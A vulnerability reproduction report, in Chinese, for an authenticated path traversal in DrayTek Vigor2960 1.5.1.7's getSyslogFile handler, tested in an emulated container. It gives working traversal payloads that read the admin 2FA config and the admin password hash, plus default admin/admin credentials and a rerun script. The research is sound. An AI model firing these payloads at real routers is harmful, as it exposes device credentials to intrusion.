# VULN-getsyslogfile-path-traversal —— DrayTek Vigor2960 1.5.1.7 认证后 `action=getSyslogFile` 的 `option` 目录穿越（任意文件读）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229，`/etc/version` = `Vigor2960 / 1.5.1.7_Beta / 1.0 / 2026-09-01 20:42:20`，来自 `V2960_1517.all`）；本地仿真镜像 `draytek-vigor2960:1.5.1.7`，镜像 digest `sha256:51d67688c797f6f52c7ec9f2330d9426c5dc80d5236f91e5e725e1699b0925c9`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 `action=getSyslogFile` 处理（handler vaddr 0x22f80）：`option = cgiGetValue("option")` 不做任何校验，`snprintf(buf, 0x80, "%s%s", "/data/log/", option)`（前缀 0x37ce0，格式 0x35f4c）→ `fopen` → 输出例程 0xd6cc 以 `Content-type: application/zip` + `Content-Disposition: attachment; filename=<option>` 头把文件内容吐出来
- 触发机理：`option` 直接拼到硬编码的 `/data/log/` 前缀之后，没有规范化/前缀校验，`../` 即逃出目录（`../../etc/config/admin2fa` → `/etc/config/admin2fa`，即 UCI 配置，符号链接到 `/etc/persistence/config`）
- 可观察现象（对照 → 触发）：
  - 对照：`option=syslog.log`（admin 会话）→ HTTP 200，正文 = `/data/log/syslog.log` 的内容（本次运行 nonce，28 字节）
  - 触发：`option=../../etc/config/admin2fa` → HTTP 200，正文 378 字节 = 容器内 `/etc/config/admin2fa` 全文（含 `config 'adminprofile' 'admin'`、`option 'lan2fa' 'disable'` 等）
  - 触发 2：`option=../../etc/persistence/data/passwd_md5` → HTTP 200，正文 32 字节 = 容器内 `/etc/persistence/data/passwd_md5`（管理员口令 MD5）
  - 上下文：同触发 body 不带会话 Cookie → HTTP 200，先输出了下载头，随后 183 字节里是 `{"response": {"status": -10, …}}`，**没有文件内容**
  - 上下文 2：`option=no_such_file_xyz.log` → HTTP 200，只有下载头，无内容
- 证据（本目录）：
  - `evidence/VULN-getsyslogfile-path-traversal.pcap` —— 73 帧真实 dumpcap 抓包（sha256 `448f885129b2c70ce406c247dc467f0fd1cad51acaea5a53da44c293c5395c58`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-getsyslogfile-path-traversal.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`

## 2. 前置条件与边界

- 需要**管理员会话**（权限门 0x1e0d4 要求 level > 3；固件出厂默认口令 `admin/admin`，仅本地仿真环境使用）；无会话只输出下载头 + `status -10`，无文件内容
- **容器侧前置**：仿真的 rootfs 里没有 `/data/log` 目录（固件里 `/data/log/` 前缀与 `/data/log/syslog` 是硬编码常量，真机上有该目录）；PoC 通过 `docker exec` 先 `mkdir -p /fw/data/log` 并写入 `/fw/data/log/syslog.log`（内容 = 本次运行 nonce），这样对照组才能读到东西 —— 这与 hunt 阶段的处理一致（hunt 第一次因为没建 `/data/log` 而被 block，补建后复现成功）
- **判据是响应正文与容器内同路径文件逐字节一致**（PoC 用 `docker exec cat` 读容器里 `/etc/config/admin2fa`、`/etc/persistence/data/passwd_md5` 做比对），不是 HTTP 200 本身；`docker exec` 不可用时判 UNVERIFIED
- 触发请求**无需** `/data/log` 存在（`../../etc/...` 会越过该前缀）；但如果 `/data/log` 不存在，对照组（`option=syslog.log`）读不到东西，所以前置仍然准备
- 只读了两个文件（UCI 的 `admin2fa` 与 `passwd_md5`）；未继续读取其他敏感文件、未做写/删
- 本 handler 不崩溃（无 SIGSEGV），本次未涉及
- 明确规定不覆盖：真机；`getSyslogFile` 的写/删路径（该 handler 只读打开并输出）；CVE-2023-1163 的旧版本（1.5.1.4/1.5.1.5）行为对比

## 3. 复现环境

- 固件：`Vigor2960_v1.5.1.7.zip`（sha256 `996316fa351d41c31ab68de364e5bf88c3f332e5873adf5bf9d5a8fa44cad185`）内 `V2960_1517.all`（sha256 `3367ec205f75bc0e02182f45d87484f0192f8951cb52866861820208d203584c`）；UBIFS rootfs 解包到镜像 `/fw`
- 架构：ARM 32-bit EABI4 LSB（glibc 2.7），容器内 `qemu-arm-static` + `chroot /fw` 跑 vendor lighttpd（mod_cgi 调 `mainfunction.cgi`）
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 <镜像 1.5.1.7>`；本次验证实例容器名 `vigor2960-rv2`、宿主端口 18122，验证完 `docker rm -f`
- 容器内 `/fw/data/log/` 由 PoC 通过 `docker exec` 创建（`mkdir -p`），`/fw/data/log/syslog.log` 内容 = 本次运行 nonce
- 与真实设备的差异：qemu-user 仿真；rootfs 里缺 `/data/log` 目录（真机由固件自带），PoC 已补建

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
until curl -s --noproxy '*' -o /dev/null -w '%{http_code}' \
      http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done
bash "$KIT/scripts/repro-verify.sh" "$PROJ/poc/vuln-getsyslogfile-path-traversal.py" \
     --target http://127.0.0.1:18096 --cve VULN-getsyslogfile-path-traversal \
     --project "$PROJ" --capture-port 18096 --update-manifest
docker rm -f vigor2960-1517
```

本次实际用的是 `VIGOR_CONTAINER=vigor2960-rv2`、`--target http://127.0.0.1:18122`、`--capture-port 18122`（抓包 filter `tcp port 18122`，见 `evidence/MAP.tsv`）；换端口时把 `--target`、`--capture-port` 与 `VIGOR_CONTAINER` 同步改掉即可。

PoC 用法：`REPRO_NONCE=RV-xxx VIGOR_CONTAINER=vigor2960-1517 python3 poc/vuln-getsyslogfile-path-traversal.py --target http://127.0.0.1:18096`（`REPRO_NONCE` 由 `repro-verify.sh` 注入，PoC 把它放进每个请求的 `X-Repro-Nonce` 头，也写进 `/fw/data/log/syslog.log` 的内容作为对照组 marker）。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-getsyslogfile-path-traversal.pcap`，73 帧，12020 字节，sha256 `448f885129b2c70ce406c247dc467f0fd1cad51acaea5a53da44c293c5395c58`
- 本次运行 nonce：`RV-4e97a0fa42a985c4fca234f8`（见 `MANIFEST.json`；`grep -ac` 该串在 PCAP 原始字节中出现 7 次 = 6 个请求的 `X-Repro-Nonce` 头 + 1 个对照组响应正文（`/data/log/syslog.log` 的内容），证明抓包来自本次 PoC 运行）
- 抓包溯源（`evidence/MAP.tsv`）：iface=`any`，filter=`tcp port 18122`，started_at=`2026-12-22T04:05:53Z`，stopped_at=`2026-12-22T04:05:59Z`，tag=`rv-VULN-getsyslogfile-path-traversal-1797912353-2482735`；MAP.tsv 该行 nonce 列已按 MANIFEST.json 对齐为本次运行 nonce `RV-4e97a0fa42a985c4fca234f8`
- `MANIFEST.json` verified_at：`2026-12-22T04:06:00Z`
- 复核：`capinfos evidence/VULN-getsyslogfile-path-traversal.pcap`；`grep -a 'RV-4e97a0fa42a985c4fca234f8' evidence/VULN-getsyslogfile-path-traversal.pcap`
- 逐流摘要（`tshark -r ... -Y 'http'`，7 个 POST 各占一个 TCP 流，其中 5 个响应落在抓包窗口内，全为 200）：

| 请求帧（流） | 请求（`POST /cgi-bin/mainfunction.cgi`，解码后 body） | 响应帧 | 响应 |
|---|---|---|---|
| 6 (0) | `action=get_validation_code&rtick=…`（46 B） | 12 | 200，text/plain `disable` |
| 22 (1) | `action=login&formusername=YWRtaW4%3D&formpassword=YWRtaW4%3D&formcaptcha=bnVsbA%3D%3D&rtick=…`（105 B） | 26 | 200，`admin` + `Set-Cookie: SESSION_ID_VIGOR=…;path=/` |
| 36 (2) | `action=getSyslogFile&option=syslog.log&rtick=…`（58 B，带会话，**对照**） | 38 | 200，28 B = `RV-4e97a0fa42a985c4fca234f8\n`（marker 内容） |
| 48 (3) | `action=getSyslogFile&option=..%2F..%2Fetc%2Fconfig%2Fadmin2fa&rtick=…`（81 B，带会话，**触发**） | 50 | 200，378 B = `/etc/config/admin2fa` 全文 |
| 60 (4) | `action=getSyslogFile&option=..%2F..%2Fetc%2Fpersistence%2Fdata%2Fpasswd_md5&rtick=…`（95 B，带会话，**触发 2**） | 62 | 200，32 B = `d144f84e2ae5d45c5cc2a4f89d17d6d4`（`/etc/persistence/data/passwd_md5`） |
| 72 (5) | 同 48 的 body（81 B，**无**会话 Cookie，**未认证上下文**） | 未落在抓包窗口内 | PoC 侧实测 200，183 B：下载头 + `{"response": {"status": -10, …}}`，无文件内容 |

（PoC 还发了一条 `option=no_such_file_xyz.log` 的对照请求，PoC 侧实测 200、95 B 只有下载头；该请求未落在本次抓包帧里。）

### 5.2 关键响应 / 日志

- 对照（`option=syslog.log`，带会话）：HTTP 200，正文 = `RV-4e97a0fa42a985c4fca234f8`（28 B，含换行）—— 即 PoC 通过 `docker exec` 写入 `/fw/data/log/syslog.log` 的内容
- 触发（`option=../../etc/config/admin2fa`，带会话）：HTTP 200，正文 378 字节，开头为

```
config 'adminprofile' 'admin'
	option 'lan2fa' 'disable'
	option 'wan2fa' 'disable'
```

  与 `docker exec vigor2960-rv2 cat /fw/etc/persistence/config/admin2fa` 输出**逐字节一致**（PoC 断言 `body.strip() == container.strip()`，378 字节）
- 触发 2（`option=../../etc/persistence/data/passwd_md5`，带会话）：HTTP 200，正文 32 字节 `d144f84e2ae5d45c5cc2a4f89d17d6d4`，与 `docker exec vigor2960-rv2 cat /fw/etc/persistence/data/passwd_md5` 输出一致 —— 这是设备上存储的管理员口令 MD5（不是明文口令）
- 未认证上下文：HTTP 200，183 字节：`Content-type: application/zip\r\nContent-Disposition: attachment; filename=../../etc/config/admin2fa\r\n` + `{"response": {"status": -10,…}}`，**无文件内容**（认证门在输出之前拒绝）
- 不存在的文件对照：HTTP 200，只有下载头，无内容
- 差异只在 `option` 是否带 `../`：只有带穿越的请求返回了 `/data/log` 之外的文件内容

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 认证 | `action=login`（admin/admin） | 返回 `admin` + `Set-Cookie: SESSION_ID_VIGOR` | 200，body `admin`，带 cookie |
| 对照 | `option=syslog.log`（带会话） | 200，正文 = `/data/log/syslog.log` 内容 | 200，28 B = nonce |
| 触发 | `option=../../etc/config/admin2fa` | 200，正文 = `/etc/config/admin2fa` | 200，378 B，与容器文件一致 |
| 触发 2 | `option=../../etc/persistence/data/passwd_md5` | 200，正文 = 32 字节 MD5 | 200，32 B `d144f84e2ae5d45c5cc2a4f89d17d6d4`，与容器文件一致 |
| 上下文 | 触发 body 无会话 Cookie | `status -10`，无文件内容 | 200，下载头 + `status -10`，无内容 |
| 上下文 | `option=no_such_file_xyz.log` | 只有下载头，无内容 | 200，95 B，无内容 |

## 7. 没测 / 未成功的部分（如实边界）

- 这一条的容器前置是 PoC 自己用 `docker exec` 建的（`mkdir -p /fw/data/log` + 写 marker）—— **hunt 阶段曾因为仿真 rootfs 缺 `/data/log` 被 block**；本次补建后复现成功，但真机上 `/data/log` 是否一定存在、内容如何，未在真机验证
- 只读了两个文件（`/etc/config/admin2fa` 与 `/etc/persistence/data/passwd_md5`）；未继续读 `/etc/passwd`、`passwd`、会话文件等，也未做写/删
- 该 ID 与 CVE-2023-1163（1.5.1.4/1.5.1.5 同名函数同参数）是同一个缺陷的「1.5.1.7 仍存在」复现，未对比旧版本固件
- 未测试 `option` 长度上限（0x80 缓冲）、未测试读目录、未测试 `fopen` 失败时的错误路径细节
- 只在 Docker + qemu-user 固件仿真（`chroot /fw`，仅 vendor lighttpd + mainfunction.cgi）验证，未上真机
- `evidence/VULN-getsyslogfile-path-traversal.pcap` 里可见对照请求的默认口令 `admin/admin` 的 base64 与会话 Cookie 值（出厂默认、仅本地仿真，非真实设备凭据；Cookie 值不在本报告中出现）；PCAP 里也含 `/etc/config/admin2fa` 的 378 字节内容与 `passwd_md5` 的 32 字节（仿真镜像里的默认配置）
- hunt 阶段证据（sealed JSON、无 PCAP）在 `../draytek_vigor2960_1.5.1.7_hunt3/hunt/findings/VULN-getsyslogfile-path-traversal.md`，与本复现交付互相独立

## 8. 参考

- 本固件静态分析：`mainfunction.cgi` handler `getSyslogFile` vaddr 0x22f80；`/data/log/` 前缀 0x37ce0；格式串 0x35f4c；输出例程 0xd6cc；`Content-Disposition` 格式 0x33f3c；权限门 0x1e0d4
- CWE-22: Improper Limitation of a Pathname to a Restricted Directory ('Path Traversal')
- 同类旧版先例：CVE-2023-1163（Vigor2960 1.5.1.4 / 1.5.1.5，同名 `getSyslogFile` 的 `option` 穿越，本条确认在 1.5.1.7 仍然存在）
